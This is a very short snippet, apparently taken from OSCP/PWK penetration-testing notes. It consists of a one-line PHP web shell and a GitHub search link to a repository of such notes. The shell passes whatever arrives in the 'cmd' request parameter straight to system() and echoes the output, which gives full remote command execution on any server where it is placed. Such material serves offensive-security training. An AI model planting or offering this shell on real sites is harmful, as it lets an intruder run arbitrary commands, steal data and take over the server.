```php
<?php if(isset($_REQUEST['cmd'])){ echo "<pre>"; $cmd = ($_REQUEST['cmd']); system($cmd); echo "</pre>"; die; }?>
```

* https://github.com/search?q=repo%3AA1vinSmith%2FOSCP-PWK+%24_REQUEST%5B%27cmd%27%5D&type=code